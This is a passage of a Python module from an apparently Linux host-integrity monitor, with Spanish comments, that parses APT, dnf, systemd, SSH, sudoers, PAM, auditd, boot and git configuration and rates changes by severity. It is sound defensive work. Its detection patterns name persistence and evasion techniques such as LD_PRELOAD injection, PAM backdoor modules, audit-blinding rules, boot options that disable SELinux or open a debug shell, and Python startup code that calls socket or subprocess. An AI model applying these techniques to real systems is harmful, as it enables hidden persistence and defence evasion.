"""Significado de la configuración crítica (B77): qué cambia de verdad, no qué bytes cambian.

Un hash de fichero no distingue un `sources.list` vacío recién creado de un repositorio sin firma: los dos
«cambian apt_sources». Estos analizadores reducen cada fichero a lo que el sistema hará con él (los
repositorios que APT usará, las órdenes que systemd ejecutará, las claves que sshd aceptará) y `classify`
compara ese significado antes y después.

Funciones puras: sin E/S, deterministas y sin excepciones. Lo que controla un atacante entra aquí, así que una
entrada que no se puede entender nunca se da por buena ni se ignora: vuelve como `Parsed(ok=False)` y el
llamador la trata como un cambio que hay que mirar.
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import re
from dataclasses import dataclass

from arx.i18n import tr
from arx.textio import textlines, textread

MAX_TEXT = 1_000_000   # 1 MB de configuración ya es sospechoso por sí mismo
MAX_ITEMS = 5_000      # repos, directivas, claves o líneas por fichero


@dataclass(frozen=True)
class Parsed:
    ok: bool
    canon: tuple | None = None
    reason: str = ""


@dataclass(frozen=True)
class Change:
    sev: str            # crit | high | med | low
    summary: str
    added: tuple = ()
    removed: tuple = ()


def _guard(text) -> str | None:
    """Motivo para no analizar, o None si el texto es analizable."""
    if not isinstance(text, str):
        return "not text"
    if len(text) > MAX_TEXT:
        return "too large"
    if "\x00" in text:
        return "binary content"
    return None


def _safe(fn):
    def wrapper(text, *args, **kwargs) -> Parsed:
        why = _guard(text)
        if why:
            return Parsed(False, None, why)
        try:
            out = fn(text, *args, **kwargs)
        except RecursionError:
            return Parsed(False, None, "too deep")
        except Exception as e:  # noqa: BLE001 - nunca se cae por lo que escribe un atacante
            return Parsed(False, None, f"unparseable ({type(e).__name__})")
        if out.ok and out.canon is not None and len(out.canon) > MAX_ITEMS:
            return Parsed(False, None, "too many items")
        return out
    wrapper.__name__ = fn.__name__
    wrapper.__doc__ = fn.__doc__
    return wrapper


def digest(p: Parsed) -> str | None:
    """Huella estable del significado (None si no se pudo analizar)."""
    if not p.ok:
        return None
    return hashlib.sha256(repr(p.canon).encode("utf-8", "backslashreplace")).hexdigest()


# ── APT: fuentes ─────────────────────────────────────────────────────────────
def _norm_uri(uri: str) -> str:
    uri = uri.strip()
    m = re.match(r"^([A-Za-z][A-Za-z0-9+.-]*)://([^/]*)(.*)$", uri)
    if m:
        uri = f"{m.group(1).lower()}://{m.group(2).lower()}{m.group(3)}"
    return uri.rstrip("/") or uri


def _yes(v: str) -> bool | None:
    v = v.strip().lower()
    if v in ("yes", "true", "1", "with"):
        return True
    if v in ("no", "false", "0", "without"):
        return False
    return None


def _signed_by(v: str) -> str:
    """Rutas o huellas, ordenadas; una clave en línea se reduce a su hash (el bloque no importa, la clave sí)."""
    v = v.strip()
    if "BEGIN PGP" in v:
        block = "\n".join(line.strip() for line in textlines(v) if line.strip() and line.strip() != ".")
        return "inline:" + hashlib.sha256(block.encode()).hexdigest()[:16]
    parts = sorted({p for p in re.split(r"[\s,]+", v) if p})
    return ",".join(parts)


def _repo(kind: str, uri: str, suite: str, comps, opts: dict) -> tuple:
    other = tuple(sorted((k, v) for k, v in opts.items() if k not in ("signed-by", "trusted", "arch")))
    return (kind, _norm_uri(uri), suite.strip(), tuple(sorted(set(comps))),
            _signed_by(opts.get("signed-by", "")), _yes(opts.get("trusted", "")) is True,
            tuple(sorted({a for a in re.split(r"[\s,]+", opts.get("arch", "")) if a})), other)


def _strip_comment(line: str) -> str:
    return re.split(r"(?:^|\s)#", line, maxsplit=1)[0].strip()


@_safe
def apt_sources(text: str, deb822: bool = False) -> Parsed:
    """Repositorios que APT usará. Vacío o solo comentarios = ningún repositorio (igual que si no existiera)."""
    repos = []
    if not deb822:
        for raw in textlines(text):
            line = _strip_comment(raw)
            if not line:
                continue
            m = re.match(r"^(deb|deb-src)\s+(?:\[([^\]]*)\]\s+)?(\S+)\s+(\S+)\s*(.*)$", line)
            if not m:
                return Parsed(False, None, "unrecognized line")
            opts = {}
            for item in (m.group(2) or "").split():
                k, sep, v = item.partition("=")
                if not sep:
                    return Parsed(False, None, "bad option")
                k = k.lower().rstrip("+-")
                opts[k] = (opts[k] + "," + v) if k in opts else v
            repos.append(_repo(m.group(1), m.group(3), m.group(4), m.group(5).split(), opts))
        return Parsed(True, tuple(sorted(set(repos))))
    for stanza in re.split(r"\n\s*\n", text):
        fields: dict[str, str] = {}
        key = None
        for raw in textlines(stanza):
            if raw.lstrip().startswith("#"):
                continue
            if raw[:1] in (" ", "\t") and key:
                fields[key] += "\n" + raw.strip()
                continue
            if not raw.strip():
                continue
            k, sep, v = raw.partition(":")
            if not sep or not k.strip() or " " in k.strip():
                return Parsed(False, None, "bad field")
            key = k.strip().lower()
            fields[key] = v.strip()
        if not fields:
            continue
        if _yes(fields.get("enabled", "yes")) is False:
            continue  # APT no la usa
        types, uris, suites = (fields.get(k, "").split() for k in ("types", "uris", "suites"))
        if not (types and uris and suites):
            return Parsed(False, None, "incomplete stanza")
        opts = {"signed-by": fields.get("signed-by", ""), "trusted": fields.get("trusted", ""),
                "arch": fields.get("architectures", "")}
        for k in ("pdiffs", "by-hash", "allow-insecure", "allow-weak", "allow-downgrade-to-insecure",
                  "check-valid-until", "check-date"):
            if k in fields:
                opts[k] = fields[k].lower()
        for t in types:
            if t not in ("deb", "deb-src"):
                return Parsed(False, None, "unknown type")
            for u in uris:
                for s in suites:
                    repos.append(_repo(t, u, s, fields.get("components", "").split(), opts))
    return Parsed(True, tuple(sorted(set(repos))))


_INSECURE_OPTS = ("allow-insecure", "allow-weak", "allow-downgrade-to-insecure")


def _repo_risky(r: tuple) -> bool:
    """Sin comprobación de firma: `trusted=yes` u opciones que aceptan repositorios inseguros."""
    _kind, _uri, _suite, _comps, _signed, trusted, _arch, other = r
    return trusted or any(k in _INSECURE_OPTS and _yes(v) for k, v in other)


# ── dnf/yum: repositorios (.repo) y dnf.conf (W9, 0.1.0) ──────────────────────
_DNF_TRUE = ("1", "true", "yes", "on")


def dnf_repos(text: str) -> Parsed:
    """Repositorios que dnf usará: (sección, url, habilitado, gpgcheck, repo_gpgcheck, llaves). Un fichero que no se
    entiende como INI no se da por bueno."""
    import configparser
    cp = configparser.ConfigParser(interpolation=None, strict=False)
    try:
        cp.read_string(text)
    except configparser.Error:
        return Parsed(False, None, "not an ini file")
    out = []
    for sec in cp.sections():
        g = lambda k, d="": cp.get(sec, k, fallback=d).strip()  # noqa: E731
        urls = " ".join(sorted(re.split(r"[\s,]+", " ".join(g(k) for k in ("baseurl", "metalink", "mirrorlist")))
                              )).strip()
        out.append(("repo", sec, urls, g("enabled", "1").lower() in _DNF_TRUE,
                    g("gpgcheck", "").lower() or "-", g("repo_gpgcheck", "").lower() or "-",
                    " ".join(sorted(re.split(r"[\s,]+", g("gpgkey")))).strip(), g("sslverify", "").lower() or "-"))
    return Parsed(True, tuple(sorted(out)))


def dnf_conf(text: str) -> Parsed:
    """Las opciones de [main] que deciden qué se instala sin comprobar (gpgcheck, localpkg_gpgcheck, sslverify…)."""
    import configparser
    cp = configparser.ConfigParser(interpolation=None, strict=False)
    try:
        cp.read_string(text)
    except configparser.Error:
        return Parsed(False, None, "not an ini file")
    out = []
    for sec in cp.sections():
        for k, v in cp.items(sec):
            out.append((f"{sec}.{k}", v.strip()))
    return Parsed(True, tuple(sorted(out)))


def _dnf_repo_unsigned(r: tuple) -> bool:
    _kind, _sec, _urls, enabled, gpgcheck, _repo_gpg, _keys, sslverify = r
    return enabled and (gpgcheck in ("0", "false", "no", "off") or sslverify in ("0", "false", "no", "off"))


# ── APT: apt.conf ────────────────────────────────────────────────────────────
_DANGER_TRUE = ("apt::get::allowunauthenticated", "acquire::allowinsecurerepositories",
                "acquire::allowdowngradetoinsecurerepositories", "acquire::allowweakrepositories")
_DANGER_FALSE_SUFFIX = ("::verify-peer", "::verify-host")
_HOOK_SUFFIX = ("::pre-invoke", "::post-invoke", "::post-invoke-success", "::pre-install-pkgs")
_DANGER_PREFIX = ("dir::bin::", "dir::etc::sourcelist", "dir::etc::sourceparts", "dir::etc::trusted",
                  "dir::etc::parts", "dir::etc::main", "apt::key::")
_HIGH_PREFIX = ("dpkg::options", "dpkg::tools::", "dir::", "apt::key-assert", "apt::key::assert-pubkey-algo")


def _conf_tokens(text: str) -> list[tuple[str, str]]:
    """Fichas de apt.conf como las lee APT: fuera de comillas, `//` y `#` comentan hasta el final de la línea
    (salvo `#include`/`#clear`, que son directivas) y `/* … */` comenta aunque abarque líneas. Dentro de
    comillas nada de eso cuenta: un `/*` en una cadena no puede esconder lo que viene detrás."""
    out, i, n = [], 0, len(text)
    while i < n:
        c = text[i]
        if c in " \t\r\n":
            i += 1
        elif c == '"':
            j = text.find('"', i + 1)
            if j < 0:
                raise ValueError("unterminated string")
            out.append(("str", text[i + 1:j]))
            i = j + 1
        elif text.startswith("/*", i):
            j = text.find("*/", i + 2)
            if j < 0:
                raise ValueError("unterminated comment")
            i = j + 2
        elif text.startswith("//", i):
            j = text.find("\n", i)
            i = n if j < 0 else j
        elif c == "#":
            m = re.match(r"#(include|clear)\b", text[i:i + 9])
            if m:  # directiva: su argumento llega hasta `;` o hasta el final de la línea
                i += len(m.group(0))
                ends = [k for k in (text.find(";", i), text.find("\n", i)) if k >= 0]
                end = min(ends) if ends else n
                out += [("dir", "#" + m.group(1)), ("str", text[i:end].strip().strip('"')), (";", ";")]
                i = end + 1 if end < n and text[end] == ";" else end
            else:
                j = text.find("\n", i)
                i = n if j < 0 else j
        elif c in "{};":
            out.append((c, c))
            i += 1
        else:
            j = i
            while j < n and text[j] not in ' \t\r\n{};"#' and not text.startswith(("//", "/*"), j):
                j += 1
            out.append(("word", text[i:j]))
            i = j
    return out


@_safe
def apt_conf(text: str) -> Parsed:
    """Directivas de apt.conf aplanadas: (clave en minúsculas, valor)."""
    scope, pending, items = [], [], []
    for kind, val in _conf_tokens(text):
        if kind in ("word", "str", "dir"):
            pending.append((kind, val))
        elif kind == "{":
            if len(pending) != 1 or pending[0][0] != "word":
                return Parsed(False, None, "bad scope")
            scope.append(pending[0][1].lower())
            pending = []
            if len(scope) > 32:
                return Parsed(False, None, "too deep")
        elif kind == "}":
            if not scope or pending:
                return Parsed(False, None, "unbalanced")
            scope.pop()
        else:  # ";"
            if not pending:
                continue  # `};` cierra un ámbito
            if pending[0][0] == "dir":
                items.append((pending[0][1], " ".join(v for _k, v in pending[1:])))
                pending = []
                continue
            words = [v for k, v in pending if k == "word"]
            values = [v for k, v in pending if k == "str"]
            pending = []
            if len(words) > 1:
                return Parsed(False, None, "bad directive")
            key = "::".join(scope + ([words[0].lower()] if words else []))
            for v in values or [""]:
                items.append((key, v))
    if scope or pending:
        return Parsed(False, None, "unbalanced")
    return Parsed(True, tuple(sorted(set(items))))


# qué paquetes conserva `apt autoremove`: no ejecuta nada ni cambia qué se instala ni de dónde
_KEEPS = ("apt::neverautoremove", "apt::neverautoremove::")


def _conf_risk(item: tuple) -> str | None:
    """crit: ejecuta órdenes, se salta firmas o redirige binarios/fuentes; high: cambia cómo actúa dpkg."""
    key, value = item
    v = _yes(value)
    if key.startswith("#include"):
        return "crit"
    if key in _DANGER_TRUE:
        return "crit" if v is True else None
    if key.startswith("acquire::") and key.endswith(_DANGER_FALSE_SUFFIX):
        return "crit" if v is False else None
    if key.endswith(_HOOK_SUFFIX) or key.startswith(_DANGER_PREFIX):
        return "crit"
    if key.startswith(_HIGH_PREFIX):
        return "high"
    if key.startswith("acquire::") and key.endswith("::check-valid-until") and v is False:
        return "med"
    return None


# ── systemd ──────────────────────────────────────────────────────────────────
_UNIT_SENSITIVE = {
    "execstart", "execstartpre", "execstartpost", "execstop", "execstoppost", "execreload", "execcondition",
    "user", "group", "supplementarygroups", "environment", "environmentfile", "passenvironment",
    "ambientcapabilities", "capabilityboundingset", "dynamicuser", "rootdirectory", "rootimage",
    "listenstream", "listendatagram", "listenseqpacket", "listenfifo", "listennetlink", "accept",
    "unit", "pathchanged", "pathmodified", "pathexists", "pathexistsglob", "directorynotempty",
    "oncalendar", "onbootsec", "onactivesec", "onunitactivesec", "onunitinactivesec", "onstartupsec",
    "onclockchange", "ontimezonechange", "what", "where",
    # dependencias que arrancan otra unidad (persistencia sin tocar Exec*)
    "wants", "requires", "requisite", "bindsto", "upholds", "onfailure", "onsuccess",
    # dónde y con qué se ejecuta
    "execsearchpath", "bindpaths", "bindreadonlypaths", "temporaryfilesystem", "mountimages",
    "extensionimages", "extensiondirectories", "workingdirectory", "umask", "setcredential", "loadcredential",
}


@_safe
def systemd_unit(text: str) -> Parsed:
    """(sección, clave, valor) en orden: dos `ExecStartPre` cuentan, y en orden."""
    items, section, parts = [], None, []
    for raw in textlines(text):
        piece = raw.strip()
        if piece.endswith("\\"):
            parts.append(piece[:-1])
            continue
        line = " ".join(parts + [piece]) if parts else piece
        parts = []
        if not line or line[0] in "#;":
            continue
        if line.startswith("[") and line.endswith("]"):
            section = line[1:-1].strip().lower()
            continue
        k, sep, v = line.partition("=")
        if not sep or not k.strip() or section is None:
            return Parsed(False, None, "bad line")
        items.append((section, k.strip().lower(), " ".join(v.split())))
    if parts:
        return Parsed(False, None, "dangling continuation")
    return Parsed(True, tuple(items))


def _unit_sensitive(item: tuple) -> bool:
    _section, key, value = item
    low = value.lower()
    return key in _UNIT_SENSITIVE or "ld_preload" in low or "ld_library_path" in low


# ── SSH: authorized_keys ─────────────────────────────────────────────────────
_KEY_TOKEN = re.compile(r"^[a-z0-9][a-z0-9.-]*(?:@[a-z0-9.-]+)?$")


def _blob(b64: str) -> tuple[str, str] | None:
    """(tipo declarado dentro del blob, huella) si `b64` es una clave pública SSH; None si no."""
    try:
        blob = base64.b64decode(b64, validate=True)
    except (binascii.Error, ValueError):
        return None
    if len(blob) < 16:
        return None
    n = int.from_bytes(blob[:4], "big")
    if not 0 < n <= 64 or len(blob) < 4 + n:
        return None
    try:
        kind = blob[4:4 + n].decode("ascii")
    except UnicodeDecodeError:
        return None
    return kind, "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")


def _key_at(parts: list[str]) -> tuple[str, str] | None:
    """Si `parts` empieza por «tipo blob» y el blob declara ese mismo tipo, (tipo, huella). Así se reconoce
    cualquier tipo que sshd acepte (certificados, sk-, los futuros) sin depender de una lista."""
    if len(parts) < 2 or not _KEY_TOKEN.match(parts[0]):
        return None
    found = _blob(parts[1])
    if found and found[0] == parts[0]:
        return parts[0], found[1]
    return None


def _split_options(line: str) -> tuple[str, str]:
    """Separa las opciones (que pueden llevar comillas con espacios) del resto."""
    quoted, i = False, 0
    while i < len(line):
        c = line[i]
        if c == "\\" and quoted:
            i += 2
            continue
        if c == '"':
            quoted = not quoted
        elif c in " \t" and not quoted:
            return line[:i], line[i:].strip()
        i += 1
    return line, ""


@_safe
def authorized_keys(text: str) -> Parsed:
    """Claves que sshd aceptará, por huella, con sus opciones. Una línea que no es una clave también cuenta
    (por su hash): sshd la ignora, pero su aparición se ve."""
    keys = set()
    for raw in textlines(text):
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        opts = ""
        key = _key_at(line.split())
        if key is None:
            opts, rest = _split_options(line)
            key = _key_at(rest.split())
        if key:
            keys.add(("key", key[0], key[1], ",".join(sorted(o.strip() for o in _split_csv(opts)))))
        else:
            keys.add(("raw", hashlib.sha256(raw.strip().encode()).hexdigest()[:16], "", ""))
    return Parsed(True, tuple(sorted(keys)))


def _split_csv(opts: str) -> list[str]:
    out, cur, quoted = [], [], False
    for c in opts:
        if c == '"':
            quoted = not quoted
        if c == "," and not quoted:
            out.append("".join(cur))
            cur = []
        else:
            cur.append(c)
    if cur:
        out.append("".join(cur))
    return [o for o in out if o.strip()]


def key_options(opts: str) -> list[str]:
    """Nombres (en minúscula) de las opciones de una clave tal como las guarda `authorized_keys`: respeta las
    comillas, así que `command="… cert-authority …"` no es la opción `cert-authority`."""
    return [o.split("=", 1)[0].strip().lower() for o in _split_csv(opts)]


# ── líneas (cron, sudoers, ld.so.preload, passwd) ────────────────────────────
@_safe
def lines(text: str, sudoers: bool = False) -> Parsed:
    """Líneas con efecto: sin comentarios ni líneas vacías, espacios normalizados, en orden (en sudoers manda
    la última regla que coincide). En sudoers, `#include`/`@include` no son comentarios, y `#1000 ALL=…` es una
    regla para el uid 1000: tomarla por comentario escondería un permiso de root."""
    out = []
    for raw in textlines(text):
        line = raw.strip()
        if not line:
            continue
        if line.startswith("#") and not (sudoers and re.match(r"^(?:#include(?:dir)?\s|#\d)", line)):
            continue
        out.append(" ".join(line.split()))
    return Parsed(True, tuple(out))


# ── clasificación ────────────────────────────────────────────────────────────
_RUNS_COMMANDS = {"cron", "cron_spool", "at_jobs", "anacron", "rc_local", "rc_local_rhel", "shell_init",
                  "shell_init_rhel", "user_shell_init", "motd", "systemd", "systemd_user",
                  # 0.1.2 · cobertura-red (06-H9)
                  "sshrc", "logrotate", "net_hooks", "unit_files"}
_ANALYZERS = {
    "apt_sources": apt_sources, "apt_conf": apt_conf, "systemd": systemd_unit,
    "unit_files": systemd_unit,
    "authorized_keys_root": authorized_keys, "authorized_keys_users": authorized_keys, "ssh_ca": authorized_keys,
    "sudoers": lines, "sudoers_d": lines, "ld_preload": lines, "cron": lines, "passwd": lines,
    "rc_local": lines, "shell_init": lines, "ld_conf": lines,
    # W0 (0.1.0)
    "systemd_user": systemd_unit, "motd": lines, "pam": lines, "udev": lines, "kmod_conf": lines, "at_jobs": lines,
    "anacron": lines, "sshd_config": lines, "nss": lines, "initramfs": lines, "user_shell_init": lines, "hosts": lines,
    # W9 (0.1.0): RHEL, Fedora, Amazon Linux
    "rpm_repos": dnf_repos, "dnf_conf": dnf_conf, "cron_spool": lines, "rc_local_rhel": lines,
    "shell_init_rhel": lines,
    # W12
    "audit_conf": lines,
    # 0.1.2 · cobertura-red (06-H9)
    "sshrc": lines, "python_startup": lines, "logrotate": lines, "net_hooks": lines, "pam_env": lines,
    "polkit": lines, "fstab": lines, "gitconfig": lines, "net_ifupdown": lines,
}

# auditd: lo que lo deja ciego (una regla «never», borrar o apagar, el registro a otra parte o sin escribir) o lo que
# ejecuta algo con cada evento (un plugin activo)
# Por su VALOR, no por la clave: auditd instalado después del sellado trae su configuración de serie (log_file, las
# acciones SUSPEND, un `-D` y un `-b` en sus reglas), que no ciega nada (revisión de la fase 7). Ciegan: una regla
# «never» o un filtro «exclude» (descarta, p. ej., todos los SYSCALL, con las claves de Arx), `-e 0`, no escribir el
# registro o llevarlo a otra parte; ejecutan algo: una acción `exec` y un plugin activo que no es del sistema.
_AUDIT_RULE_BLIND = re.compile(r"(?:^|\s)-[aA]\s*(?:never\b|\w+,never\b|exclude\b|\w+,exclude\b|exclude,\w+)|"
                               r"^-e\s*0\b", re.I)
_AUDIT_CONF_BLIND = re.compile(r"^(?:write_logs\s*=\s*no\b|log_format\s*=\s*nolog\b|"
                               r"log_file\s*=\s*(?!/var/log/audit/)\S|\w+_action\s*=\s*(?:exec|ignore)\b|"
                               r"dispatcher\s*=)", re.I)
_AUDIT_SYSTEM_BIN = ("/sbin/", "/usr/sbin/", "/usr/bin/", "/bin/", "/usr/lib/", "/usr/libexec/", "/lib/", "/usr/lib64/")


def _audit_blinding(added, after) -> list:
    out = [i for i in added if _AUDIT_RULE_BLIND.search(str(i)) or _AUDIT_CONF_BLIND.search(str(i))]
    if any(re.match(r"^active\s*=\s*yes\b", str(i), re.I) for i in added):
        lines = [str(x) for x in ((after.canon or ()) if after is not None else ())]
        path = next((m.group(1) for x in lines if (m := re.match(r"^path\s*=\s*(\S+)", x, re.I))), "")
        if not path.startswith(_AUDIT_SYSTEM_BIN) or ".." in path:
            out += [i for i in added if re.match(r"^(?:active|path)\s*=", str(i), re.I)]
    return out


# sshd: lo que decide quién entra y cómo (una puerta trasera de una línea)
_SSHD_CRIT = ("authorizedkeyscommand", "authorizedprincipalscommand", "permitemptypasswords yes")
_SSHD_HIGH = ("authorizedkeysfile", "authorizedprincipalsfile", "trustedusercakeys", "permitrootlogin yes",
              "passwordauthentication yes", "kbdinteractiveauthentication yes", "challengeresponseauthentication yes",
              "forcecommand", "match ", "include ", "permituserenvironment yes", "allowusers", "allowgroups",
              "pubkeyauthentication", "usepam")
_PAM_CRIT = ("pam_exec", "pam_permit", "pam_script")


def _sshd_risk(line: str) -> str:
    low = line.lower()
    if any(low.startswith(k) for k in _SSHD_CRIT):
        return "crit"
    if any(low.startswith(k) for k in _SSHD_HIGH):
        return "high"
    return "med"


def _pam_risk(line: str) -> str:
    low = line.lower()
    if any(k in low for k in _PAM_CRIT) or re.search(r"\s/[^\s]+\.so\b", low):
        return "crit"  # una orden en cada autenticación, «vale cualquiera», o un módulo fuera de su sitio
    if "sufficient" in low.split()[:2] or low.split()[:1] == ["auth"]:
        return "high"
    return "med"


# ── 0.1.2 · cobertura-red (revisión 0.1.2, 06-H9) ────────────────────────────
# El arranque: grub.cfg lo regenera update-grub con cada kernel nuevo. Con las versiones de los kernels normalizadas
# (vmlinuz-6.8.0-51-generic → vmlinuz-*), una actualización no cambia el significado; lo que sí, una opción nueva en la
# línea del kernel. /proc/cmdline es la del arranque actual: cambia al reiniciar con otra.
_KVER = re.compile(r"\b\d+\.\d+(?:\.\d+)*(?:-[\w.+~]+)?\b")
_UUID = re.compile(r"\b[0-9a-f]{8}-(?:[0-9a-f]{4}-){3}[0-9a-f]{12}\b", re.I)
_BOOT_DANGER = re.compile(r"(?:^|[\s\"'])(?:init|rdinit)=[^\s\"']*|(?:^|\s)single(?=[\s\"']|$)|"
                          r"(?:^|[\s\"'])(?:apparmor=0|selinux=0|enforcing=0|security=none|module\.sig_enforce=0|lockdown=none|"
                          r"audit=0|ima_appraise=off|ima=off|systemd\.unit=emergency(?:\.target)?|rd\.break|"
                          r"nokaslr|mitigations=off|"
                          # revisión S12: una shell de root en tty9 sin contraseña, y otro LSM en lugar del de siempre
                          r"systemd\.debug_shell(?:=\S+)?|security=(?!apparmor\b|selinux\b)\S+)(?=[\s\"']|$)", re.I)


_LSM_LIST = re.compile(r"(?:^|[\s\"'])lsm=([^\s\"']*)")
_PREEMPT = re.compile(r"(?:^|[\s\"'])preempt=[^\s\"']*")
LSM_NEEDED = ("landlock", "bpf")       # lo que Arx usa para negar
CMDLINE = "/proc/cmdline"


def _lsm_lost(line: str) -> set[str]:
    """Los que Arx usa, están ahora en el núcleo y esa línea dejaría fuera."""
    said = _LSM_LIST.findall(line)
    if not said:
        return set()
    try:
        now = textread("/sys/kernel/security/lsm").strip().split(",")
    except OSError:
        now = LSM_NEEDED
    return {f"lsm= ({n})" for n in LSM_NEEDED if n in now and n not in said[-1].split(",")}


def _boot_danger(line: str) -> set[str]:
    """Las opciones de una línea de arranque que se saltan o apagan una defensa."""
    from arx.modules import sysctls
    return {m.group().strip(" \t\"'") for m in _BOOT_DANGER.finditer(line)} | _lsm_lost(line) | set(sysctls.on_cmdline(line))


def _new_options(options, added: tuple, removed: tuple, running: bool) -> list:
    """Las líneas añadidas con alguna de esas opciones que no estuviera ya en lo que se quitó (la misma línea, con otra cosa
    cambiada) o, si `running`, en el arranque de ahora (la entrada de un núcleo nuevo lleva las del anterior)."""
    if not (bad := {i: got for i in added if (got := options(str(i)))}):
        return []
    known = set().union(*(options(str(i)) for i in removed))
    if running:
        try:
            known |= options(textread(CMDLINE, errors="replace"))
        except OSError:
            pass
    return [i for i, got in bad.items() if got - known]


@_safe
def sysctl_lines(text: str) -> Parsed:
    """Lo que un fichero de sysctl.d pone en las claves que cuentan: el resto no dice nada."""
    from arx.modules import sysctls
    return Parsed(True, tuple(f"{k}={v}" for k, v in sysctls.values(text)))


@_safe
def boot_lines(text: str) -> Parsed:
    out = []
    for raw in textlines(text):
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        out.append(_UUID.sub("<uuid>", _KVER.sub("<ver>", " ".join(line.split()))))
    return Parsed(True, tuple(sorted(set(out))))


_LOGROTATE_SCRIPTS = ("postrotate", "prerotate", "firstaction", "lastaction", "preremove")


@_safe
def logrotate_lines(text: str) -> Parsed:
    """Las líneas de logrotate, con las de sus scripts (postrotate … endscript) marcadas «run: …»: esas corren como root
    en cada rotación; una ruta de registro o una opción, no."""
    out, in_script = [], False
    for raw in textlines(text):
        line = " ".join(raw.strip().split())
        if not line or line.startswith("#"):
            continue
        word = line.split()[0].lower()
        if in_script:
            if word == "endscript":
                in_script = False
                continue
            out.append(f"run: {line}")
            continue
        if word in _LOGROTATE_SCRIPTS:
            in_script = True
            rest = line[len(word):].strip()
            if rest:
                out.append(f"run: {rest}")
            continue
        out.append(line)
    return Parsed(True, tuple(out))


_PY_DANGER = re.compile(r"\b(?:exec|eval|compile|__import__|subprocess|os\.system|os\.popen|socket|urllib|"
                        r"http\.client|base64|marshal|zlib|ctypes|pty)\b")
_ENV_DANGER = re.compile(r"^\s*(?:export\s+)?(?:LD_PRELOAD|LD_LIBRARY_PATH|LD_AUDIT|PYTHONPATH|PYTHONSTARTUP|PERL5OPT|"
                         r"PERL5LIB|RUBYOPT|NODE_OPTIONS|BASH_ENV|ENV|PROMPT_COMMAND|GCONV_PATH|SSL_CERT_FILE)\b", re.I)
_POLKIT_YES = re.compile(r"Result\.YES\b|Result(?:Any|Inactive|Active)\s*=\s*yes\b", re.I)
_FSTAB_WEAK = re.compile(r"^\S+\s+(?:/tmp|/var/tmp|/dev/shm|/home|/run)\s+\S+\s+\S*\b(?:exec|suid|dev)\b|"
                         r"\s(?:/proc(?:/\d+)?|/bin|/sbin|/usr\S*|/etc|/lib\S*|/boot)\s+\S+\s+\S*\bbind\b", re.I)
_GIT_RISK = re.compile(r"^(?:hookspath|fsmonitor|sshcommand|askpass|pager|editor|gitproxy|sshcommand)\s*=|"
                       r"^\w[\w.-]*\s*=\s*!", re.I)
# revisión S12: la configuración de git, sección a sección (`[core] pager = …` en una línea, `[credential] helper`,
# `[gpg] program`, `[include] path`): «sección.clave=valor»
_GIT_SECTION = re.compile(r'^\[\s*([A-Za-z0-9.-]+)(?:\s+"((?:[^"\\]|\\.)*)")?\s*\](.*)$')
_GIT_EXEC = re.compile(r"^(?:core\.(?:hookspath|fsmonitor|sshcommand|askpass|pager|editor|gitproxy)|sequence\.editor|"
                       r"diff\.external|pager\.[^=]+|uploadpack\.packobjectshook|filter\..+\.(?:clean|smudge|process)|"
                       r"diff\..+\.(?:textconv|command)|merge\..+\.driver)=", re.I)
_GIT_PROGRAM = re.compile(r"^(?:credential(?:\..+)?\.helper|gpg(?:\.[^.=]+)?\.program)=(.*)$", re.I)
_GIT_INCLUDE = re.compile(r"^include(?:if\..+)?\.path=", re.I)


@_safe
def gitconfig_lines(text: str) -> Parsed:
    out, section = [], ""
    for raw in textlines(text):
        line = raw.strip()
        if not line or line[0] in "#;":
            continue
        m = _GIT_SECTION.match(line)
        if m:
            section = m.group(1).lower() + (f".{m.group(2)}" if m.group(2) is not None else "")
            line = m.group(3).strip()
            if not line or line[0] in "#;":
                continue
        key, sep, value = line.partition("=")
        out.append(f"{section}.{key.strip().lower()}={value.strip() if sep else 'true'}")
    return Parsed(True, tuple(out))


def git_runs(item: str) -> bool:
    """¿Esta entrada hace que git ejecute algo? Un alias con «!», las claves que son una orden, y un ayudante de
    credenciales o un programa de firma con una ruta propia (no un programa del sistema ni un nombre del PATH)."""
    if _GIT_EXEC.match(item) or re.match(r"^alias\.[^=]+=\s*!", item, re.I) or _GIT_RISK.search(item):
        return True
    m = _GIT_PROGRAM.match(item)
    if m:
        v = m.group(1).strip().strip('"')
        return v.startswith("!") or (v.startswith(("/", "~")) and not v.startswith(("/usr/", "/bin/", "/sbin/")))
    return False


_IFUPDOWN_HOOKS = ("up", "down", "pre-up", "post-up", "pre-down", "post-down")


@_safe
def ifupdown_lines(text: str) -> Parsed:
    """/etc/network/interfaces: las órdenes de up/post-up… (corren como root al subir o bajar la red) marcadas «run: …»;
    una dirección o una ruta, no."""
    out = []
    for raw in textlines(text):
        line = " ".join(raw.strip().split())
        if not line or line.startswith("#"):
            continue
        word = line.split()[0].lower()
        out.append(f"run: {line[len(word):].strip()}" if word in _IFUPDOWN_HOOKS else line)
    return Parsed(True, tuple(out))


_ANALYZERS.update({"gitconfig": gitconfig_lines, "net_ifupdown": ifupdown_lines, "sysctl_conf": sysctl_lines})


def _classify_0_1_2(group: str, added: tuple, removed: tuple) -> Change | None:
    """Los grupos de persistencia de 0.1.2 (la descarga-y-ejecución ya salió antes como crítica)."""
    if group == "sshrc":
        if added:
            return Change("high", tr("new line in a file that {what}: {items}", what=tr("runs at every SSH login"),
                                     items=_short(added)), added, removed)
        return Change("low", tr("line removed from a file that {what}: {items}", what=tr("runs at every SSH login"),
                                items=_short(removed)), added, removed)
    if group == "python_startup":
        bad = [i for i in added if _PY_DANGER.search(str(i))]
        if bad:
            return Change("crit", tr("Python runs this at every start of any Python program: {items}",
                                     items=_short(bad)), added, removed)
        code = [i for i in added if str(i).startswith(("import ", "import\t")) or "(" in str(i)]
        if code or added:
            return Change("high" if code else "med", tr("Python startup file changed (.pth or sitecustomize): {items}",
                                                        items=_short(code or added)), added, removed)
        return Change("low", tr("Python startup file lost entries: {items}", items=_short(removed)), added, removed)
    if group == "logrotate":
        cmds = [i for i in added if str(i).startswith("run: ")]
        if cmds:
            return Change("high", tr("a log rotation script runs a new command as root: {items}", items=_short(cmds)),
                          added, removed)
        if added:
            return Change("med", tr("log rotation changed: {items}", items=_short(added)), added, removed)
        return Change("low", tr("log rotation lost entries: {items}", items=_short(removed)), added, removed)
    if group == "net_hooks":
        if added:
            return Change("high", tr("new line in a file that {what}: {items}",
                                     what=tr("runs as root at every network event"), items=_short(added)),
                          added, removed)
        return Change("low", tr("line removed from a file that {what}: {items}",
                                what=tr("runs as root at every network event"), items=_short(removed)), added, removed)
    if group == "pam_env":
